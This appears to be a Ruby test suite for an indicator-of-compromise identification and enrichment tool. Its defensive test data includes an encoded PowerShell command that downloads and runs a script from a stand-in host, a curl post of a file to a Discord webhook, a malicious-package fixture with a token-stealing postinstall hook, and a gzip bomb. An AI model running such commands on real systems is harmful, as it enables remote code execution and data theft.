# frozen_string_literal: true

require_relative 'helper'

# The other 195 or so kinds: recognizing them, reading them, and asking about them.
class KindsTest < ScoutTest
  GOOD = JSON.parse(File.read(File.expand_path('../schema/examples.valid.json', __dir__)))['iocs']

  def test_everything_in_the_schema_can_be_named
    assert_equal 211, Kinds::ROWS.size
    refused = GOOD.reject { |x| IOC.identify("#{x['type']}:#{x['value']}") }
    assert_empty refused.map { |x| x['type'] }
    # Kept as it was given, apart from what's meant to change (case, wallets, secrets).
    changed = GOOD.reject { |x| IOC.identify("#{x['type']}:#{x['value']}")[1].casecmp?(x['value']) }
    assert_empty changed.map { |x| x['type'] } - %w[saas_webhook mac_address]
  end

  def test_told_apart_by_shape
    {
      '\\\\.\\pipe\\msagent_7a' => :named_pipe, 'PROPFIND' => :http_method, 'cpe:2.3:a:apache:log4j:2.14.1:*:*:*:*:*:*:*' => :cpe, '1.2.3.4:4444' => :ip_port, 'evil.com:8443' => :host_port,
      'S-1-5-21-1-2-3-500' => :windows_sid, 'AKIAIOSFODNN7EXAMPLE' => :aws_access_key_id, 'pkg:npm/left-pad@1.0.0' => :package, 'Global\\Foo' => :mutex, 'CWE-79' => :weakness, 'GB82WEST12345698765432' => :iban,
      'powershell -nop -w hidden -enc aQBlAHgAIAAxAA==' => :command_line, 'HKLM\\Software\\Foo' => :registry_key, '.lockbit' => :ransomware_extension, 'com.evil.bankbot' => :android_package, 'vitalik.eth' => :blockchain_domain,
      '!!! HOW TO DECRYPT !!!.txt' => :file, 'C:\\Users\\Public\\a.exe' => :file_path, '/etc/cron.d/x' => :file_path, '@some_channel' => :telegram_account, 'https://github.com/a/b' => :code_repository, 'scattered spider' => :name
    }.each { |text, type| assert_equal type, IOC.identify(text)&.first, text }
    assert_nil IOC.identify('4624'), 'a bare number could be anything'
    assert_nil IOC.identify('visit evil.com and bad.net now')
  end

  def test_a_hash_goes_by_what_the_text_calls_it
    text = "imphash: 84c82835a5d21bbcf75a61706d8ab549\nJA3 e7d705a3286e19ea42f587b344ee6865\nmd5 = 0123456789abcdef0123456789abcdef"
    assert_equal %i[imphash ja3 md5], IOC.extract(text).map(&:type)
  end

  def test_a_webhook_loses_its_secret_everywhere
    url = 'https://discord.com/api/webhooks/123456789012345678/TheSecretPart'
    [IOC.identify(url), IOC.identify("saas_webhook:#{url}"), IOC.extract("posts to #{url} hourly").first.to_a.first(2)].each do |type, value|
      assert_equal :saas_webhook, type
      refute_includes value, 'TheSecretPart'
    end
    r = look("curl -d @x #{url}")
    refute_includes r.links.map(&:value).join, 'TheSecretPart'
  end

  # ---- read without asking anybody ----

  def test_what_can_be_read_out_of_it
    enc = ['IEX (iwr http://evil.example.com/a.ps1)'.encode('UTF-16LE')].pack('m0')
    {
      "powershell -w hidden -enc #{enc}" => ['decodes to', 'IEX (iwr http://evil.example.com/a.ps1)'], 'ASIAQNZGKIQY56JQ7WML' => ['AWS account', '029608264753'],
      'S-1-5-21-1-2-3-502' => ['that is', /golden tickets/], 'discord_id:80351110224678912' => ['made on', '2015-08-10'], 'GB82WEST12345698765432' => ['checksum', 'right'], 'GB83WEST12345698765432' => nil,
      '{3f2504e0-4f89-11d3-9a0c-0305e82c3301}' => ['made on', '1999-08-10'], 'email_thread_index:AQHZ0dGPkUbOaV2vWk6JvE0bT2w0Aw==' => ['thread started', /\A2023-08-1[89]/], 'HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU' => ['this spot', /ClickFix/],
      'd41d8cd98f00b204e9800998ecf8427e' => ['careful', /empty file/], '021000021' => ['Federal Reserve district', 'New York'], 'imei:490154203237518' => ['checksum', 'right'], 'card_bin:411111' => ['card network', 'Visa']
    }.each do |what, (label, want)|
      next unless label

      assert_operator want, :===, said(look(what), label).first, what
    end
    r = look("powershell -w hidden -enc #{enc}")
    assert link(r, 'http://evil.example.com/a.ps1'), 'what was hidden inside can be hunted next'
    assert_equal ['T1204.004'], look('HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU').links.select { |l| l.type == :attack }.map(&:value)
  end

  def test_nothing_encoded_is_run_and_a_bomb_is_only_peeked_at
    bomb = StringIO.new(+''.b).tap { |io| Zlib::GzipWriter.new(io).tap { |z| z.write('A' * 20_000_000) }.finish }.string
    out = Decode.layers("$x=[Convert]::FromBase64String(\"#{[bomb].pack('m0')}\")")
    assert_operator out.first.bytesize, :<=, 1_048_576
    assert_empty Decode.layers('powershell -enc notbase64!!')
  end

  def test_what_is_somebodys_never_leaves
    ['+14155550123', 'session_or_token_id:abc', 'bank_account:12345678', 'ASIAQNZGKIQY56JQ7WML', 'persona:Some Person', 'user_principal_name:bob@corp.example.com', 'imsi:310150123456789'].each do |what|
      r = look(what)
      assert_empty @fetch.told, what
      refute(r.links.any? { |l| l.rel == 'search by hand' }, what)
    end
    Kinds::PRIVATE.each { |t| assert(hunt.plan(t, 'x').all? { |s, no| s.local? || no }, t) }
  end

  # ---- asked about ----

  def test_a_malicious_package
    r = look('pkg:npm/%40evil/thing@1.0.1', { /osv/ => '{"vulns":[{"id":"MAL-2026-1","summary":"steals tokens"},{"id":"GHSA-1","aliases":["CVE-2026-1"]}]}',
                                               /npmjs/ => JSON.generate(time: { created: '2026-12-01T00:00:00Z', '1.0.1': '2026-12-02T00:00:00Z' }, 'dist-tags': { latest: '1.0.1' }, maintainers: [{ name: 'mallory' }],
                                                                        versions: { '1.0.1': { scripts: { postinstall: 'node steal.js' } } }, repository: { url: 'git+https://github.com/real/project.git' }) })
    assert_match(/steals tokens/, said(r, 'malicious').first)
    assert_equal ['node steal.js'], said(r, 'runs on postinstall')
    assert link(r, 'npm/mallory')
    assert link(r, 'https://github.com/real/project')
    assert link(r, 'CVE-2026-1')
    assert_includes @fetch.asked, 'https://registry.npmjs.org/@evil%2Fthing'
  end

  def test_two_domains_in_one_tenant
    id = '72f988bf-86f1-41af-91ab-2d7cd011db47'
    also = { /microsoftonline/ => JSON.generate(issuer: "https://login.microsoftonline.com/#{id}/v2.0", tenant_region_scope: 'WW') }
    ties = Ties.find([look('one.com', also), look('two.com', also)])
    assert_equal 'strong', ties.find { |t| t.value == id }&.strength
  end

  def test_the_lists_for_tools_drivers_and_ransomware
    rmm = JSON.generate([{ Name: 'AnyDesk', Description: 'remote desktop', Details: { PEMetadata: { Filename: 'AnyDesk.exe' }, InstallationPaths: [] }, Artifacts: { Network: [{ Domains: ['*.net.anydesk.com', 's3.amazonaws.com', 'user_managed'] }] } },
                         { Name: 'Other', Details: { PEMetadata: [{ Filename: '' }] }, Artifacts: nil }])
    also = { /lolrmm/ => rmm, /loldrivers/ => JSON.generate([{ Tags: ['gdrv.sys'], Category: 'vulnerable driver', MitreID: 'T1068', KnownVulnerableSamples: [{ SHA256: 'AB' * 32 }] }]),
             /ja3_fingerprints/ => "# comment\r\n#{'ab' * 16},2020-01-01,2020-02-02,TrickBot C2\r\n", /clusters.ransomware/ => JSON.generate(values: [{ value: 'LockBit', meta: { extensions: ['.lockbit'], 'ransomnotes-filenames': ['Restore-My-Files.txt'] } }]) }
    assert_equal ['AnyDesk'], said(look('anydesk.exe', also), 'remote access tool')
    r = look('relay.net.anydesk.com', also)
    assert_equal ['AnyDesk'], said(r, 'remote access tool')
    refute link(r, 's3.amazonaws.com')
    assert link(look('gdrv.sys', also), 'ab' * 32)
    assert_includes leads(look("ja3:#{'ab' * 16}", also)), 'TrickBot'
    assert_equal ['LockBit'], leads(look('.lockbit', also))
    assert_equal ['LockBit'], leads(look('Restore-My-Files.txt', also))
  end

  def test_gone_from_the_store_is_an_answer
    assert_match(/Taken down/, said(look("chromium_extension_id:#{'a' * 32}"), 'in the store').first)
    assert_equal ['Good Thing'], said(look("chromium_extension_id:#{'a' * 32}", { /chromewebstore/ => '<title>Good Thing - Chrome Web Store</title>' }), 'called')
  end

  def test_everything_said_is_explained
    src = Dir["#{__dir__}/../lib/scout/{sources,more_sources,decode}.rb"].map { |f| File.read(f) }.join
    assert_empty src.scan(/q\.fact\(["']([^"'#]+)["']/).flatten.uniq - Explain::FACTS.keys
    IOC::TYPES.each { |t| assert_match(/\S{2,}.*\.\z/m, Explain.kind(t), t) }
  end
end
